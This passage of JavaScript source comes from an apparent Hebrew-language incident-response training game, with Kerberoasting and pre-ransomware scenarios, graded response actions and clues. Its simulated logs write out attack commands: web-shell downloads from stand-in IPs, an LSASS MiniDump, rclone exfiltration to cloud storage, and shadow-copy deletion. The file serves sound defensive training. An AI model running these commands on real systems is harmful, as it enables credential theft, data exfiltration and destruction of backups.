    { id: 'rc4', q: 'גם SCAN-02 מבקש כרטיסי RC4 כל יום. למה הוא פחות חשוד?', opts: ['כי הוא בתוך הרשת', 'כי זה מכשיר ישן שמבקש כרטיס אחד לשירות אחד באופן קבוע, ולא שלושה חשבונות שירות בבת אחת ממחשב של משתמש', 'כי RC4 תמיד תקין', 'כי זה ביום'], ans: 1, explain: 'RC4 לבדו לא מוכיח כלום. הדפוס מוכיח: כמה חשבונות שירות שונים, בשניות, ממחשב של משתמש רגיל.' },
  ],
  actions: (v, run) => [
    { id: 'disable-adm', group: 'ps', label: 'השבתת helpdesk.adm', cmd: 'Disable-ADAccount -Identity helpdesk.adm', check: run => off(run, 'helpdesk.adm'), grade: 'required', why: 'הדלת האחורית. השבתה ולא מחיקה, כדי לשמור ראיות.' },
    { id: 'rm-adm', group: 'ps', label: 'הוצאת helpdesk.adm מ-Domain Admins', cmd: "Remove-ADGroupMember -Identity 'Domain Admins' -Members helpdesk.adm", check: run => !inGroup(run, 'helpdesk.adm', 'Domain Admins'), grade: 'good', why: 'גם אם החשבון יופעל בטעות, שלא יחזור עם הרשאות.' },
    { id: 'rm-svc', group: 'ps', label: 'הוצאת svc-sql מ-Domain Admins', cmd: "Remove-ADGroupMember -Identity 'Domain Admins' -Members svc-sql", check: run => !inGroup(run, 'svc-sql', 'Domain Admins'), grade: 'required', why: 'SQL Server לא צריך הרשאות מנהל דומיין. זו הסיבה שפיצוח אחד נתן לתוקף את הכל.' },
    { id: 'reset-svc', group: 'ps', label: 'איפוס הסיסמה של svc-sql (סיסמה ארוכה וחדשה)', cmd: PWD('svc-sql'), check: run => run.pwdResets('svc-sql') > 0, grade: 'required', why: 'הסיסמה בידי התוקף. בלי איפוס הוא ממשיך להשתמש בה.' },
    { id: 'sql-svc', group: 'comm', label: 'לתאם עם ה-DBA את עדכון הסיסמה בשירות SQL ב-SQL01', grade: 'good', cost: 2, why: 'אחרי איפוס, שירות SQL ייכשל באתחול הבא אם לא יעדכנו אצלו את הסיסמה.' },
    { id: 'iso-ws1', group: 'edr', label: 'בידוד WS-SALES-01 (maya.bar)', grade: 'required', cost: 2, why: 'שם רץ הקוד של התוקף. משם הוא פועל.' },
    { id: 'iso-ws4', group: 'edr', label: 'בידוד WS-SALES-04 (hila.peled)', grade: 'good', cost: 2, why: 'גם שם נפתח המסמך. מי שבדק את היקף הפישינג מצא את זה.' },
    { id: 'reset-maya', group: 'ps', label: 'איפוס הסיסמה של maya.bar', cmd: PWD('maya.bar'), check: run => run.pwdResets('maya.bar') > 0, grade: 'good', why: 'התוקף פעל בהקשר שלה ויכול היה לאסוף את הסיסמה שלה.' },
    { id: 'block', group: 'net', label: `חסימת ${v.c2} בחומת האש`, grade: 'good', cost: 1, why: 'משם הורד הסקריפט. חסימה מקשה על שאר התחנות שאולי נדבקו.' },
    { id: 'krbtgt', group: 'ps', label: 'איפוס krbtgt (פעם אחת עכשיו, ושוב אחרי שכפול)', cmd: PWD('krbtgt'), check: run => run.pwdResets('krbtgt') === 1, grade: 'good', why: 'לתוקף היו הרשאות מנהל דומיין במשך שעות. אין עדות לגניבת krbtgt, אבל זה הצעד הזהיר.' },
    { id: 'krbtgt2', group: 'ps', label: 'איפוס שני ומיידי של krbtgt', cmd: PWD('krbtgt') + '   # פעם שנייה, מיד', check: run => run.pwdResets('krbtgt') >= 2, grade: 'harmful', why: 'שני איפוסים ברצף, בלי לחכות לשכפול, פוסלים את כל הכרטיסים בארגון ויוצרים תקלות אימות.' },
    { id: 'gmsa', group: 'comm', label: 'המלצה: gMSA ל-SQL, ביטול RC4 ובדיקת כל חשבונות השירות עם SPN', grade: 'good', cost: 1, why: 'ל-gMSA יש סיסמה אקראית ארוכה שמתחלפת לבד: Kerberoasting לא מפצח אותה.' },
    { id: 'del-svc', group: 'ps', label: 'מחיקת svc-sql', cmd: 'Remove-ADUser -Identity svc-sql', check: run => !U(run, 'svc-sql'), grade: 'harmful', why: 'מחיקה מפילה את SQL Server בייצור ומוחקת ראיות. מאפסים סיסמה ומורידים הרשאות.' },
    { id: 'dis-svc', group: 'ps', label: 'השבתת svc-sql', cmd: 'Disable-ADAccount -Identity svc-sql', check: run => off(run, 'svc-sql') && !!U(run, 'svc-sql'), grade: 'harmful', why: 'השבתת חשבון השירות מפילה את SQL Server. איפוס סיסמה בתיאום עדיף.' },
    { id: 'dis-eli', group: 'ps', label: 'השבתת eli.katz', cmd: 'Disable-ADAccount -Identity eli.katz', check: run => off(run, 'eli.katz'), grade: 'harmful', why: 'אלי יצר את ron.azoulay כחלק מהעבודה הרגילה שלו. אין לו קשר לתוקף.' },
    { id: 'del-ron', group: 'ps', label: 'מחיקת ron.azoulay', cmd: 'Remove-ADUser -Identity ron.azoulay', check: run => !U(run, 'ron.azoulay'), grade: 'harmful', why: 'עובד חדש שהתחיל היום. אין קשר לאירוע.' },
    { id: 'dis-maint', group: 'ps', label: 'השבתת sql.maint', cmd: 'Disable-ADAccount -Identity sql.maint', check: run => off(run, 'sql.maint'), grade: 'required', onlyAfter: 'svc-back', why: 'הדלת האחורית השנייה, שנוצרה כי svc-sql לא אופס.' },
  ],
  after(run) {
    const out = [];
    const holds = [!run.didAction('iso-ws1') ? '192.168.30.52' : null, !run.didAction('iso-ws4') ? '192.168.30.104' : null].filter(Boolean);
    if (holds.length && !run.pwdResets('svc-sql') && U(run, 'svc-sql')) {
      const ip = holds[0], evs = [];
      evs.push(run.ev(4768, 'DC01', 5, { TargetUserName: 'svc-sql', ServiceName: 'krbtgt', ServiceSid: run.w.sid('krbtgt'), TicketOptions: '0x40810010', Status: '0x0', TicketEncryptionType: '0x12', PreAuthType: '2', IpAddress: ip }, 'svcanom'));
      const dn = 'CN=SQL Maintenance,CN=Users,DC=corp,DC=local';
      evs.push(run.ev(4720, 'DC01', 7, { SubjectUserName: 'svc-sql', TargetUserName: 'sql.maint', SamAccountName: 'sql.maint', DisplayName: 'SQL Maintenance', UserPrincipalName: 'sql.maint@corp.local', PrivilegeList: '-', TargetSid: 'S-1-5-21-1835013981-4079726815-2550300455-1611' }));
      evs.push(run.ev(4728, 'DC01', 8, { SubjectUserName: 'svc-sql', MemberName: dn, MemberSid: 'S-1-5-21-1835013981-4079726815-2550300455-1611', TargetUserName: 'Domain Admins' }));
      out.push({ key: 'svc-back', text: `התוקף חזר עם הסיסמה של svc-sql מ-${ip} ויצר מנהל חדש: sql.maint, ישר ל-Domain Admins. הסיסמה לא אופסה${holds.length ? ', ונשארה לו תחנה פעילה' : ''}.`, events: evs, apply: run2 => { run2.w.addUser({ sam: 'sql.maint', display: 'SQL Maintenance', ou: 'CN=Users', sid: 'S-1-5-21-1835013981-4079726815-2550300455-1611', created: new Date(run2.simNow()), memberOf: ['Domain Admins'] }); } });
    }
    if (holds.length && !off(run, 'helpdesk.adm') && inGroup(run, 'helpdesk.adm', 'Domain Admins')) out.push({ key: 'adm-back', text: `helpdesk.adm התחבר שוב ל-DC01 מ-${holds[0]}. החשבון עדיין פעיל ועם הרשאות.`, events: [run.ev(4624, 'DC01', 10, RDP('DC01', 'helpdesk.adm', holds[0] === '192.168.30.52' ? 'WS-SALES-01' : 'WS-SALES-04', holds[0]))] });
    return out;
  },
  debrief: v => ({
    verdict: 'פריצה אמיתית: פישינג, Kerberoasting, וחשבון שירות עם הרשאות Domain Admin.',
    story: [['2017', 'svc-sql נוצר עם סיסמה שלא הוחלפה מאז, ונכנס ל-Domain Admins.'], [`אתמול ${v.T.doc}`, `maya.bar פתחה את ${v.doc}. המאקרו הריץ PowerShell מ-${v.c2}. (גם hila.peled, ב-14:05.)`], [`אתמול ${v.T.roast}`, 'Invoke-Kerberoast: כרטיסי RC4 לשלושה חשבונות שירות. הפיצוח נעשה מחוץ לרשת.'], [v.T.svc, 'svc-sql מתחבר מהתחנה של maya.'], [v.T.user, 'svc-sql יוצר את helpdesk.adm.'], [v.T.da, 'helpdesk.adm נכנס ל-Domain Admins.'], [v.T.rdp, 'RDP ל-DC01, ייצוא כל המשתמשים והמחשבים.'], ['08:05', 'ההתראה נקראת.']],
    lessons: ['כל חשבון משתמש עם SPN חשוף ל-Kerberoasting: כל משתמש בדומיין יכול לבקש את הכרטיס ולפצח אותו בשקט.', 'הסימן ביומן: 4769 עם 0x17 (RC4) לכמה חשבונות שירות בבת אחת, ממחשב של משתמש.', 'חשבונות שירות לא צריכים להיות Domain Admins. gMSA פותר גם את בעיית הסיסמה.', 'עוקבים אחרי מי שביצע את הפעולה (SubjectUserName), לא רק אחרי היעד.', 'בודקים היקף: פישינג נשלח בדרך כלל לכמה אנשים.', 'לא כל שינוי בבוקר הוא של התוקף: עובד חדש הוא עבודה רגילה.'],
    mitre: [['T1566.001', 'Spearphishing Attachment'], ['T1204.002', 'Malicious File'], ['T1059.001', 'PowerShell'], ['T1558.003', 'Kerberoasting'], ['T1078.002', 'Domain Accounts'], ['T1136.002', 'Create Domain Account'], ['T1098', 'Account Manipulation'], ['T1087.002', 'Domain Account Discovery']],
  }),
};

/* ======================================================================== 4. an hour before the encryption */
const ransom = {
  id: 'ransom', n: 4, title: 'שעה לפני ההצפנה', level: 3, levelLabel: 'מתקדמים', minutes: 35, urgent: true,
  sub: 'מחיקת עותקי צל בשרת הקבצים, באמצע הלילה. השעון רץ.',
  alertAt: [23, 47], par: 32,
  autoFound: ['vss'],
  vars(r) { return { atk: '192.0.2.' + r.int(150, 220), dl: '198.51.100.' + r.int(20, 29), lsassPid: String(r.int(600, 760)) }; },
  deadline: {
    minutes: 40, penalty: 15, clue: 'task',
    label: 'ההצפנה מתוזמנת ל-00:30', unknown: 'מתי ההצפנה? עוד לא ידוע', savedShort: 'ההצפנה נמנעה', impactShort: 'ההצפנה רצה ב-00:30',
    prevented: run => run.didAction('edr-task') || run.didAction('edr-quar'),
    impact(run) {
      const evs = [], exe = 'C:\\ProgramData\\Microsoft\\Crypto\\svchost.exe';
      evs.push(run.ev(4688, 'FS01', 3, PROC('FS01$', exe, exe + ' -p E:\\ -n 8 --silent', 'C:\\Windows\\System32\\svchost.exe', { SubjectUserSid: 'S-1-5-18', SubjectLogonId: '0x3e7', TokenElevationType: '%%1936', MandatoryLabel: 'S-1-16-16384' }), 'impact'));
      const files = ['Finance\\Salaries\\Salaries-2026-Q3.xlsx', 'Finance\\Budget\\Budget-2027-draft.xlsx', 'Finance\\Invoices\\INV-88412.pdf', 'Sales\\Leads-2026.xlsx', 'HR\\Contracts\\contract-ron.azoulay.pdf', 'Finance\\README-RESTORE.txt'];
      files.forEach((f, i) => evs.push(run.ev(4663, 'FS01', 3.2 + i * 0.1, { SubjectUserSid: 'S-1-5-18', SubjectUserName: 'FS01$', SubjectLogonId: '0x3e7', ObjectServer: 'Security', ObjectType: 'File', ObjectName: 'E:\\Shares\\' + f + (f.endsWith('.txt') ? '' : '.lockd'), HandleId: IR.hex(run.w.r, 3), AccessList: '%%4417', AccessMask: '0x2', ProcessId: '0x1f04', ProcessName: exe }, 'impact')));
      return evs;
    },
    impactText: '00:30: המשימה המתוזמנת רצה. קבצים בשיתופים של FS01 מוצפנים (סיומת .lockd), ובכל תיקייה נוצר README-RESTORE.txt.',
    savedText: '00:30 עבר בשקט: המשימה לא רצה, וההצפנה נמנעה.',
  },
  brief: v => ({
    from: 'מערכת ה-EDR', channel: 'התראה בזמן אמת, 23:47',
    text: ['vssadmin מחק את כל עותקי הצל (Shadow Copies) בשרת הקבצים, ומיד אחריו wbadmin ו-bcdedit. ככה נראות הדקות שלפני הצפנה.', 'התוקף עוד לא הצפין. אם יש תזמון, צריך למצוא ולעצור אותו לפני שהוא רץ. אפשר לפעול כבר מעכשיו.'],
    alert: { rule: 'Shadow copy deletion · Inhibit system recovery', severity: 'קריטית', host: 'FS01', time: '23:46', details: [['פקודה', 'vssadmin delete shadows /all /quiet'], ['חשבון', 'CORP\\dana.levi'], ['אחריה', 'wbadmin delete catalog, bcdedit recoveryenabled No']] },
  }),
  env: v => [['FS01, DC01 ועוד', 'מעבירים יומנים ל-SOC01'], ['WEB01 (פורטל ספקים)', 'לא מעביר יומנים. יומני IIS נאספו ל-C:\\IR\\WEB01, ואפשר לשאול אותו ישירות'], ['שעון', 'הזמן רץ עם כל פעולה. פעולות תגובה פתוחות כבר עכשיו']],
  build(w, v) {
    const r = w.r; v.T = {};
    w.noise(-1, w.t(1, 30, 0, 1));
    const dana = w.user('dana.levi');
    /* the vendor portal on WEB01: ordinary vendor traffic */
    const vendors = ['vendor-integrat', 'vendor-orlog', 'vendor-matan', 'vendor-pigua', 'vendor-netcom'];
    for (const day of [-1, 0]) for (let k = 0; k < 70; k++) { const t = w.t(r.int(7, 20), r.int(0, 59), r.int(0, 59), day); const vu = r.pick(vendors); w.iis('WEB01', t, { 'cs-method': r.pick(['GET', 'GET', 'POST']), 'cs-uri-stem': r.pick(['/portal/login.aspx', '/portal/orders.aspx', '/portal/invoices.aspx', '/portal/default.aspx', '/portal/css/site.css']), 'cs-username': r.chance(0.6) ? vu : '-', 'c-ip': '198.51.100.' + r.int(100, 220), 'cs(User-Agent)': 'Mozilla/5.0+(Windows+NT+10.0;+Win64;+x64)+AppleWebKit/537.36+(KHTML,+like+Gecko)+Chrome/128.0.0.0+Safari/537.36' }); }
    /* 19:52: an unauthenticated upload, then a web shell */
    const tu = w.t(19, 52, 7); v.T.upload = hm(tu);
    const atkUA = 'python-requests/2.31.0';
    const shell = (t, cmd, tag) => w.iis('WEB01', t, { 'cs-uri-stem': '/portal/files/help.aspx', 'cs-uri-query': 'cmd=' + cmd, 'c-ip': v.atk, 'cs(User-Agent)': atkUA, 'time-taken': String(r.int(200, 3000)) }, tag);
    w.iis('WEB01', w.at(tu, 0, -40), { 'cs-uri-stem': '/portal/upload.aspx', 'c-ip': v.atk, 'cs(User-Agent)': atkUA }, null);
    w.iis('WEB01', tu, { 'cs-method': 'POST', 'cs-uri-stem': '/portal/upload.aspx', 'cs-uri-query': 'folder=files', 'c-ip': v.atk, 'cs(User-Agent)': atkUA }, 'webshell');
    shell(w.at(tu, 0, 31), 'whoami', 'webshell');
    shell(w.at(tu, 1, 5), 'whoami+/priv', 'webshell');
    shell(w.at(tu, 3, 12), `powershell+-c+iwr+http://${v.dl}/ps.exe+-o+C:\\Windows\\Temp\\ps.exe`, 'webshell');
    shell(w.at(tu, 4, 2), 'C:\\Windows\\Temp\\ps.exe+-i+-c+cmd', 'webshell');
    /* 20:41: SYSTEM on WEB01; LSASS is dumped (dana.levi left an RDP session open there two days ago) */
    const tl = w.t(20, 41, 26); v.T.lsass = hm(tl);
    w.emit(4104, 'WEB01', tl, SB(`rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump ${v.lsassPid} C:\\Windows\\Temp\\debug.bin full`, r), 'lsass');
    w.emit(4104, 'WEB01', w.at(tl, 1, 10), SB('Compress-Archive -Path C:\\Windows\\Temp\\debug.bin -DestinationPath C:\\inetpub\\portal\\files\\d.zip', r), 'lsass');
    w.iis('WEB01', w.at(tl, 2, 3), { 'cs-uri-stem': '/portal/files/d.zip', 'c-ip': v.atk, 'cs(User-Agent)': atkUA, 'time-taken': '8122' }, 'webshell');
    /* 21:05: dana.levi, from WEB01 to the file server */
    const td = w.t(21, 5, 22); v.T.dana = hm(td);
    const lid = IR.hex(r, 7);
    w.emit(4624, 'FS01', td, Object.assign(NET_NTLM('dana.levi', 'WEB01', '192.168.10.30'), { TargetLogonId: lid }), 'dana');
    w.emit(4672, 'FS01', td, { SubjectUserName: 'dana.levi', SubjectLogonId: lid, PrivilegeList: DA_PRIVS });
    w.emit(5140, 'FS01', w.at(td, 0, 2), { SubjectUserName: 'dana.levi', SubjectLogonId: lid, ObjectType: 'File', IpAddress: '192.168.10.30', ShareName: '\\\\*\\ADMIN$', ShareLocalPath: '\\??\\C:\\Windows', AccessMask: '0x1', AccessList: '%%4416' }, 'dana');
    w.emit(5140, 'FS01', w.at(td, 0, 3), { SubjectUserName: 'dana.levi', SubjectLogonId: lid, ObjectType: 'File', IpAddress: '192.168.10.30', ShareName: '\\\\*\\C$', ShareLocalPath: '\\??\\C:\\', AccessMask: '0x1', AccessList: '%%4416' }, 'dana');
    dana.lastLogon = td;
    /* 22:09: rclone copies the Finance share out */
    const tx = w.t(22, 9, 40); v.T.exfil = hm(tx);
    w.emit(4104, 'FS01', tx, SB(`Invoke-WebRequest -Uri http://${v.dl}/rc.zip -OutFile C:\\ProgramData\\rc.zip; Expand-Archive C:\\ProgramData\\rc.zip C:\\ProgramData\\rclone`, r), 'exfil');
    w.emit(4688, 'FS01', w.at(tx, 1, 12), PROC('dana.levi', 'C:\\ProgramData\\rclone\\rclone.exe', 'C:\\ProgramData\\rclone\\rclone.exe copy E:\\Shares\\Finance mega:bk-fin --transfers 16 --exclude *.mp4 -q', 'C:\\Windows\\System32\\cmd.exe'), 'exfil');
    /* 23:36-23:40: the payload, a service and a scheduled task for 00:30 */
    const tp = w.t(23, 36, 18); v.T.payload = hm(tp);
    w.emit(4104, 'FS01', tp, SB(`Invoke-WebRequest -Uri http://${v.dl}/upd.bin -OutFile C:\\ProgramData\\Microsoft\\Crypto\\svchost.exe`, r), 'payload');
    const ts = w.t(23, 38, 2); v.T.svc = hm(ts);
    w.emit(7045, 'FS01', ts, { ServiceName: 'WinUpdSvc', ImagePath: '%COMSPEC% /Q /c C:\\ProgramData\\Microsoft\\Crypto\\svchost.exe --stage', ServiceType: 'user mode service', StartType: 'demand start', AccountName: 'LocalSystem' }, 'service');
    const tt = w.t(23, 40, 11); v.T.task = hm(tt);
    const runDate = w.t(0, 30, 0, 1); const iso = `${runDate.getFullYear()}-${pad(runDate.getMonth() + 1)}-${pad(runDate.getDate())}T00:30:00`;
    v.taskXml = `<?xml version="1.0" encoding="UTF-16"?><Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task"><RegistrationInfo><Author>CORP\\dana.levi</Author><URI>\\Microsoft\\Windows\\WindowsUpdate\\Sync</URI></RegistrationInfo><Triggers><TimeTrigger><StartBoundary>${iso}</StartBoundary><Enabled>true</Enabled></TimeTrigger><BootTrigger><Enabled>true</Enabled></BootTrigger></Triggers><Principals><Principal id="Author"><UserId>S-1-5-18</UserId><RunLevel>HighestAvailable</RunLevel></Principal></Principals><Settings><Hidden>true</Hidden></Settings><Actions Context="Author"><Exec><Command>C:\\ProgramData\\Microsoft\\Crypto\\svchost.exe</Command><Arguments>-p E:\\ -n 8 --silent</Arguments></Exec></Actions></Task>`;
    w.emit(4698, 'FS01', tt, { SubjectUserName: 'dana.levi', TaskName: '\\Microsoft\\Windows\\WindowsUpdate\\Sync', TaskContent: v.taskXml }, 'task');
    /* 23:44: WEB01's Security log is cleared (earlier Security events there are gone) */
    const tc = w.t(23, 44, 51); v.T.clear = hm(tc);
    w.emit(1102, 'WEB01', tc, { SubjectUserSid: 'S-1-5-18', SubjectUserName: 'WEB01$', SubjectLogonId: '0x3e7' }, 'logclear');
    /* 23:46: inhibit recovery */
    const tv = w.t(23, 46, 3);
    w.emit(4688, 'FS01', tv, PROC('dana.levi', 'C:\\Windows\\System32\\vssadmin.exe', 'vssadmin delete shadows /all /quiet', 'C:\\Windows\\System32\\cmd.exe', { TokenElevationType: '%%1937', MandatoryLabel: 'S-1-16-12288' }), 'vss');
    w.emit(4688, 'FS01', w.at(tv, 0, 9), PROC('dana.levi', 'C:\\Windows\\System32\\wbadmin.exe', 'wbadmin delete catalog -quiet', 'C:\\Windows\\System32\\cmd.exe', { TokenElevationType: '%%1937', MandatoryLabel: 'S-1-16-12288' }), 'vss');
    w.emit(4688, 'FS01', w.at(tv, 0, 14), PROC('dana.levi', 'C:\\Windows\\System32\\bcdedit.exe', 'bcdedit /set {default} recoveryenabled No', 'C:\\Windows\\System32\\cmd.exe', { TokenElevationType: '%%1937', MandatoryLabel: 'S-1-16-12288' }), 'vss');
    w.iisFile('WEB01', true); w.evtx('WEB01');
  },
  clues: [
    { key: 'vss', lane: 'impact', title: 'מחיקת עותקי צל', mitre: ['T1490', 'Inhibit System Recovery'], text: () => 'ב-23:46 ב-FS01, כ-dana.levi: vssadmin delete shadows, wbadmin delete catalog ו-bcdedit recoveryenabled No. ההתראה.', hint1: '', hint2: '' },
    { key: 'task', lane: 'execution', title: 'מה רץ ב-00:30', mitre: ['T1053.005', 'Scheduled Task'],
      text: v => `ב-${v.T.task} dana.levi יצרה ב-FS01 משימה מוסתרת \\Microsoft\\Windows\\WindowsUpdate\\Sync, שתריץ את C:\\ProgramData\\Microsoft\\Crypto\\svchost.exe על E:\\ ב-00:30, וגם בכל הפעלה מחדש (BootTrigger). זו ההצפנה.`,
      hint1: 'מחיקת עותקי צל היא הכנה. מה יריץ את ההצפנה עצמה? חפשו משימה מתוזמנת (4698) או שירות (7045) שנוצרו הערב ב-FS01.',
      hint2: "Get-WinEvent -FilterHashtable @{LogName='ForwardedEvents'; Id=4698,7045} | Format-List TimeCreated, MachineName, Message" },
    { key: 'service', lane: 'lateral-movement', title: 'שירות זמני', mitre: ['T1569.002', 'Service Execution'],
      text: v => `ב-${v.T.svc} הותקן ב-FS01 השירות WinUpdSvc שמריץ את אותו svchost.exe מ-ProgramData. הרצה מרחוק בסגנון PsExec.`,
      hint1: 'תוקפים מריצים קוד בשרת מרוחק דרך שירות זמני. יומן System רושם התקנת שירות כ-7045.',
      hint2: "Get-WinEvent -FilterHashtable @{LogName='ForwardedEvents'; Id=7045} | Format-List TimeCreated, MachineName, Message" },
    { key: 'payload', lane: 'command-and-control', title: 'מאיפה הגיע הקובץ', mitre: ['T1105', 'Ingress Tool Transfer'],
      text: v => `ב-${v.T.payload} PowerShell ב-FS01 הוריד את svchost.exe מ-http://${v.dl}/upd.bin. svchost.exe אמיתי לא יושב ב-ProgramData.`,
      hint1: 'FS01 מעביר גם את יומן PowerShell. מה הורד לשרת הערב? (אירוע 4104)',
      hint2: "Get-WinEvent -FilterHashtable @{LogName='ForwardedEvents'; Id=4104; StartTime=(Get-Date).AddHours(-5)} | Format-List TimeCreated, MachineName, Message" },
    { key: 'dana', lane: 'lateral-movement', title: 'dana.levi מ-WEB01', mitre: ['T1021.002', 'SMB/Windows Admin Shares'],
      text: v => `ב-${v.T.dana} dana.levi (Domain Admin) התחברה ל-FS01 ב-NTLM מ-192.168.10.30, שהוא WEB01, ופתחה את ADMIN$ ו-C$. מנהלת IT לא עובדת משרת פורטל הספקים בתשע בערב.`,
      hint1: 'מאיפה dana.levi התחברה ל-FS01 הערב? כניסות רשת (4624, סוג 3) שומרות את כתובת המקור.',
      hint2: "Get-WinEvent -FilterHashtable @{LogName='ForwardedEvents'; Id=4624; Data='dana.levi'} -MaxEvents 15 | Format-Table TimeCreated, MachineName, @{n='Type';e={$_.Properties[8].Value}}, @{n='From';e={$_.Properties[11].Value}}, @{n='IP';e={$_.Properties[18].Value}} -AutoSize" },
    { key: 'exfil', lane: 'exfiltration', title: 'הוצאת מידע', mitre: ['T1567.002', 'Exfiltration to Cloud Storage'],
      text: v => `ב-${v.T.exfil} הורד rclone ל-FS01 והעתיק את E:\\Shares\\Finance לאחסון בענן (mega:bk-fin). המידע כבר בחוץ: גם אם ההצפנה תיעצר, זו כבר דליפה.`,
      hint1: 'לפני הצפנה, תוקפים בדרך כלל מוציאים מידע לסחיטה כפולה. מה עוד רץ ב-FS01 הערב? (4688)',
      hint2: "Get-WinEvent -FilterHashtable @{LogName='ForwardedEvents'; Id=4688; Data='dana.levi'} | Select-Object TimeCreated, MachineName, @{n='Cmd';e={$_.Properties[8].Value}}" },
    { key: 'webshell', lane: 'initial-access', title: 'הכניסה: WEB01', mitre: ['T1190', 'Exploit Public-Facing Application'], need: 2,
      text: v => `ביומן ה-IIS של WEB01: ב-${v.T.upload} (שעון ישראל) העלאה ל-/portal/upload.aspx מ-${v.atk} בלי הזדהות, ומיד אחר כך פקודות דרך /portal/files/help.aspx?cmd=. זו Web Shell.`,
      hint1: 'WEB01 הוא שרת חשוף לאינטרנט, והתחברות של dana.levi ממנו לא הגיונית. יומני IIS שלו נאספו ל-C:\\IR\\WEB01 (שעון UTC). חפשו בקשות מוזרות.',
      hint2: "Select-String -Path C:\\IR\\WEB01\\*.log -Pattern 'upload|help.aspx'" },
    { key: 'lsass', lane: 'credential-access', title: 'הסיסמה של dana', mitre: ['T1003.001', 'LSASS Memory'],
      text: v => `ב-${v.T.lsass} רץ ב-WEB01 comsvcs.dll MiniDump על LSASS (PID ${v.lsassPid}), והקובץ נארז ל-d.zip והורד דרך האתר. dana.levi השאירה שם סשן פתוח, וכך הסיסמה שלה נגנבה.`,
      hint1: 'איך התוקף השיג את הסיסמה של dana? WEB01 לא מעביר יומנים, אבל אפשר לשאול אותו ישירות. יומן PowerShell (4104) שרד שם.',
      hint2: "Get-WinEvent -ComputerName WEB01 -FilterHashtable @{LogName='Microsoft-Windows-PowerShell/Operational'; Id=4104} | Format-List TimeCreated, Message" },
    { key: 'logclear', lane: 'defense-evasion', title: 'מחיקת עקבות', mitre: ['T1070.001', 'Clear Windows Event Logs'],
      text: v => `ב-${v.T.clear} נמחק יומן Security של WEB01 (1102). לכן אין שם עדות לכניסות. יומן PowerShell ויומני IIS לא נמחקו.`,
      hint1: 'למה ביומן Security של WEB01 כמעט אין אירועים? בדקו את האירוע הראשון שבו.',
      hint2: 'Get-WinEvent -ComputerName WEB01 -LogName Security -Oldest -MaxEvents 5 | Format-List TimeCreated, Id, Message' },
  ],
  findings: v => [
    { id: 'when', q: 'מתי תתחיל ההצפנה אם לא עושים כלום?', opts: ['כבר התחילה', 'ב-00:30, ושוב בכל הפעלה מחדש של FS01', 'רק כשמישהו יפתח קובץ', 'מחר בבוקר'], ans: 1, explain: 'במשימה יש TimeTrigger ל-00:30 ו-BootTrigger. כיבוי השרת רק דוחה אותה.' },
    { id: 'entry', q: 'מה הייתה נקודת הכניסה?', opts: ['פישינג לדנה', 'העלאת Web Shell לפורטל הספקים ב-WEB01', 'RDP חשוף', 'ספק שנפרץ'], ans: 1, explain: `העלאה אנונימית ל-upload.aspx מ-${v.atk}, ואחריה help.aspx?cmd=.` },
    { id: 'creds', q: 'איך התוקף השיג את פרטי ההזדהות של dana.levi?', opts: ['ניחש את הסיסמה', 'שאב אותם מזיכרון LSASS ב-WEB01, שבו היה לה סשן פתוח', 'פישינג', 'Kerberoasting'], ans: 1, explain: 'MiniDump של LSASS עם comsvcs.dll, אחרי השגת SYSTEM דרך ה-Web Shell.' },
    { id: 'leak', q: 'האם יש דליפת מידע?', opts: ['לא, רק הצפנה', 'כן: rclone העתיק את שיתוף Finance לענן לפני ההצפנה', 'רק אם משלמים', 'אי אפשר לדעת'], ans: 1, explain: 'זו "סחיטה כפולה": גם אם ההצפנה נמנעת, המידע כבר אצל התוקף, ומחייב טיפול משפטי ודיווח.' },
    { id: 'off', q: 'למה לא פשוט לכבות את FS01?', opts: ['כי אסור לכבות שרתים', 'כי המשימה תרוץ בהפעלה הבאה (BootTrigger), והכיבוי מוחק ראיות בזיכרון ומשבית את כולם', 'כי זה ייקח יותר מדי זמן', 'כן, זה הפתרון הנכון'], ans: 1, explain: 'בידוד ברשת משאיר את השרת דלוק לחקירה. את המשימה עצמה צריך להסיר.' },
  ],
  actions: (v, run) => [
    { id: 'edr-task', group: 'edr', label: 'EDR: מחיקת המשימה \\Microsoft\\Windows\\WindowsUpdate\\Sync ב-FS01', grade: 'required', cost: 2, apply: run => { run.addEvent(run.ev(4699, 'FS01', 0, { SubjectUserSid: 'S-1-5-18', SubjectUserName: 'FS01$', SubjectLogonId: '0x3e7', TaskName: '\\Microsoft\\Windows\\WindowsUpdate\\Sync', TaskContent: run.v.taskXml })); }, reply: 'המשימה נמחקה. ב-FS01 נרשם 4699.', why: 'זה מה שמונע את ההצפנה ב-00:30.' },
    { id: 'edr-quar', group: 'edr', label: 'EDR: עצירה והסגר של C:\\ProgramData\\Microsoft\\Crypto\\svchost.exe', grade: 'required', cost: 2, reply: 'הקובץ הועבר להסגר. Hash: SHA256 נשמר לחיפוש בשאר השרתים.', why: 'בלי הקובץ אין מה להריץ, גם אם נשאר תזמון שלא מצאתם.' },
    { id: 'edr-svc', group: 'edr', label: 'EDR: הסרת השירות WinUpdSvc ב-FS01', grade: 'good', cost: 2, why: 'עוד דרך שבה התוקף יכול להריץ את הקובץ שוב.' },
    { id: 'iso-fs', group: 'edr', label: 'בידוד FS01 ברשת (ה-EDR נשאר מחובר)', grade: 'required', cost: 2, why: 'עוצר את המשך הוצאת המידע ואת הגישה של התוקף לשרת. השרת נשאר דלוק לחקירה.' },
    { id: 'iso-web', group: 'edr', label: 'בידוד WEB01 ברשת', grade: 'required', cost: 2, why: 'נקודת הכניסה. כל עוד ה-Web Shell נגיש, התוקף יכול לחזור.' },
    { id: 'shell', group: 'edr', label: 'איסוף עותק של help.aspx לראיה ומחיקתו מ-WEB01', grade: 'good', cost: 2, why: 'סוגר את הדלת ושומר ראיה.' },
    { id: 'dis-dana', group: 'ps', label: 'השבתת dana.levi', cmd: 'Disable-ADAccount -Identity dana.levi', check: run => off(run, 'dana.levi'), grade: 'required', why: 'הסיסמה של מנהלת דומיין בידי התוקף.' },
    { id: 'reset-dana', group: 'ps', label: 'איפוס הסיסמה של dana.levi', cmd: PWD('dana.levi'), check: run => run.pwdResets('dana.levi') > 0, grade: 'good', why: 'כשהחשבון יחזור לשימוש, לא עם הסיסמה שנגנבה.' },
    { id: 'block', group: 'net', label: `חסימת ${v.atk} ו-${v.dl} בחומת האש`, grade: 'good', cost: 1, why: 'הכתובות של התוקף ושל שרת ההורדות.' },
